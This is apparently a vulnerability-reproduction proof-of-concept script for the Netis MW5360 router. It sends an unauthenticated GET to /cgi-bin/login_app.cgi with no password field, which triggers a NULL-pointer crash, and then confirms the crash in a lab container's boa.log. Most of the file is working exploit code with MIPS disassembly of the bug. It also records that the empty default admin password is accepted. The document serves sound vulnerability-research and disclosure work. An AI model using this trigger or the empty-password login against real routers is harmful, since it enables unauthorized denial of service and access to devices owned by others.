#!/usr/bin/env python3
"""VULN-mw5360-39-nullderef-loginapp - Netis MW5360 V1.0.1.7563 login_app.cgi NULL-pointer deref (CWE-476).

`/cgi-bin/login_app.cgi` is dispatched to handler `login_app` (0x421a1c) with flags == 2 in
IGD_CGI_FUN_MAP, i.e. reachable before any login check.

Static data flow (netis.cgi.mips, MIPS32-LE):

    00421a54  lw  $a0, 0x6c($fp)            ; params list
    00421a58  a1 = "password"               ; 0x42932c
    00421a60  jal get_form_value            ; -> $v0 = NULL when the parameter is absent
    00421a68  sw  $v0, 0x18($fp)
    00421a6c  apmib_get(0x15e, $fp+0x1c)    ; stored admin password into a stack buffer
    00421a84  lw  $a0, 0x18($fp)            ; a0 = NULL
    00421a88  a1 = $fp+0x1c
    00421a8c  jal strcmp                    ; strcmp(NULL, stored) -> SIGSEGV

get_form_value (0x407728) returns a NULL pointer when the named field is missing from the
request; login_app passes that pointer to strcmp() without checking.  The binary's own SIGSEGV
handler (segv_handler, 0x4071d0) writes one line to /var/log/boa.log:

    ./login_app.cgi(segv_handler+0x40)[0x4071d0]

and the CGI child dies mid-request (HTTP 200, empty body).  boa itself stays up.

Checks (all must hold for PASS):
  1. baseline: /var/log/boa.log carries no segv_handler line;
  2. unauthenticated context: skk_get.cgi?app=routerState reports login_flag=0 (no Cookie sent);
  3. control: POST password=wrongpw -> HTTP 200 ["21"], no new segv line;
  4. control: POST password=       -> HTTP 200 ["SUCCESS"], no new segv line;
  5. trigger: GET /cgi-bin/login_app.cgi (no password field) -> HTTP 200 empty body and
     boa.log gains exactly one `./login_app.cgi(segv_handler+0x40)[0x4071d0]` line;
  6. after: /login.html still answers 200 (boa alive; only the CGI child died).

The boa.log observation is done through `docker exec` in the lab container (the image only
publishes 80/tcp); that helper is lab-specific and documented in the report.

Usage:
    python3 poc/vuln-mw5360-39-nullderef-loginapp.py --target http://127.0.0.1:56464
    REPRO_NONCE=RV-... python3 poc/vuln-mw5360-39-nullderef-loginapp.py --target 127.0.0.1 --port 56464
"""
import argparse
import os
import re
import subprocess
import sys
import traceback
import urllib.error
import urllib.request

STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
TARGET_CGI = "/cgi-bin/login_app.cgi"
SEGV_MARK = "segv_handler"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=15):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    """Lab helper: find the docker container whose published port is `port`."""
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if ":%d->" % port in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, text=True, errors="replace", timeout=15)
        return r.returncode, (r.stdout or "") + (r.stderr or "")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def segv_lines(container):
    rc, out = dexe(container, "cat /var/log/boa.log 2>/dev/null")
    return [l.strip() for l in out.splitlines() if SEGV_MARK in l]


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name + (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host:port or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--container", default=None, help="lab docker container name (auto-detected)")
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    print("target=%s nonce=%s" % (base, nonce() or "-"))

    container = args.container
    if not container:
        container, why = find_container(port)
        if container is None:
            print("[FAIL] find container for port %d: %s" % (port, why))
            finish("UNVERIFIED", "cannot locate lab container publishing port %d: %s" % (port, why))
    print("container=%s" % container)

    checks = Checks()

    # --- 1. baseline: no segv_handler line in boa.log -------------------------
    before = segv_lines(container)
    checks.add("baseline: boa.log has no segv_handler line", len(before) == 0,
               "segv_lines=%d" % len(before))

    # --- 2. unauthenticated context ------------------------------------------
    st, body = http_request(base + STATE_QUERY)
    m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
    lf = m.group(1) if m else "?"
    checks.add("unauthenticated context: skk_get routerState login_flag=0 (no cookie)",
               st == 200 and lf == "0", "HTTP %d login_flag=%s" % (st, lf))

    # --- 3. control: wrong password ------------------------------------------
    st_c1, body_c1 = http_request(base + TARGET_CGI, method="POST",
                                  data=b"password=wrongpw",
                                  headers={"Content-Type": "application/x-www-form-urlencoded"})
    after_c1 = segv_lines(container)
    checks.add('control: POST password=wrongpw -> ["21"], no segv',
               st_c1 == 200 and body_c1.strip() == '["21"]' and len(after_c1) == 0,
               "HTTP %d body=%r segv_lines=%d" % (st_c1, body_c1.strip()[:40], len(after_c1)))

    # --- 4. control: empty password (shipped default admin password is "") ----
    st_c2, body_c2 = http_request(base + TARGET_CGI, method="POST",
                                  data=b"password=",
                                  headers={"Content-Type": "application/x-www-form-urlencoded"})
    after_c2 = segv_lines(container)
    checks.add('control: POST password= (empty) -> ["SUCCESS"], no segv',
               st_c2 == 200 and body_c2.strip() == '["SUCCESS"]' and len(after_c2) == 0,
               "HTTP %d body=%r segv_lines=%d" % (st_c2, body_c2.strip()[:40], len(after_c2)))

    # --- 5. trigger: login_app.cgi without the password field ----------------
    st_t, body_t = http_request(base + TARGET_CGI, method="GET")
    after = segv_lines(container)
    new = after[len(after_c2):]
    hits = [l for l in new if "login_app.cgi" in l]
    print("trigger GET %s -> HTTP %d body=%r new_segv=%r" % (TARGET_CGI, st_t, body_t[:40], new))
    checks.add("trigger: GET login_app.cgi (no password field) returns HTTP 200 empty body",
               st_t == 200 and body_t.strip() == "", "HTTP %d body=%r" % (st_t, body_t[:40]))
    checks.add("trigger: boa.log gains one ./login_app.cgi(segv_handler+0x40)[0x4071d0] line",
               len(after) == len(after_c2) + 1 and len(hits) == 1,
               "segv_lines %d->%d new=%r" % (len(after_c2), len(after), new))

    # --- 6. boa itself stays alive -------------------------------------------
    st_a, _ = http_request(base + "/login.html")
    checks.add("after: /login.html still answers 200 (boa alive)", st_a == 200, "HTTP %d" % st_a)

    if args.json:
        import json
        print(json.dumps({"checks": checks.items, "container": container}, ensure_ascii=False, indent=2))

    ev = ("unauthenticated GET /cgi-bin/login_app.cgi without the password field -> HTTP %d empty body "
          "and boa.log gained %r (segv lines %d->%d); controls password=wrongpw -> %s and password= -> %s "
          "with no segv; login_flag=%s; boa alive after (login.html HTTP %d)"
          % (st_t, hits[0] if hits else None, len(after_c2), len(after),
             body_c1.strip()[:16], body_c2.strip()[:16], lf, st_a))
    finish("PASS" if checks.all_ok else "FAIL", ev)


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
